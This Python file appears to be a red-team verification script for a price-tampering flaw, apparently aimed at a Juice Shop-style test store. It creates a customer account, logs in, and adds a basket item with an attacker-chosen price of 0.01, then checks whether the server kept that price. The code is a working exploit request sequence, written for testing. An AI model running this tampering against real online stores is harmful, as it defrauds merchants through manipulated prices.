import secrets

from redteam.transport.client import TransportClient


def verify_price_tampering(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms workflow bypass (price tampering) only when the server actually
    stores/returns our manipulated price instead of recalculating it from
    the real product price — never on a 200 response alone.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"price_{suffix}@example.com"
    password = "Password123!"

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )

    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    login_data = login.json()["authentication"]
    print("LOGIN:", login.status_code, login.text[:400])
    token = login_data["token"]
    basket_id = login_data.get("bid")

    # Get the real price of product id 1 (Apple Juice)
    real = client.request("GET", f"{base_url}/api/Products/1")
    real_price = real.json()["data"]["price"]

    tampered_price = 0.01  # attacker-chosen price

    add_item = client.request(
        "POST", f"{base_url}/api/BasketItems/",
        json={"BasketId": basket_id, "ProductId": 1, "quantity": 1, "price": tampered_price},
        headers={"Authorization": f"Bearer {token}"},
    )
    print("ADD ITEM:", add_item.status_code, add_item.text[:300])

    body = add_item.text
    confirmed = (
        add_item.status_code == 201
        and f'"price":{tampered_price}' in body.replace(" ", "")
    )

    client.close()
    return {
        "confirmed": confirmed,
        "real_price": real_price,
        "tampered_price": tampered_price,
        "status_code": add_item.status_code,
        "body_preview": body[:300],
    }
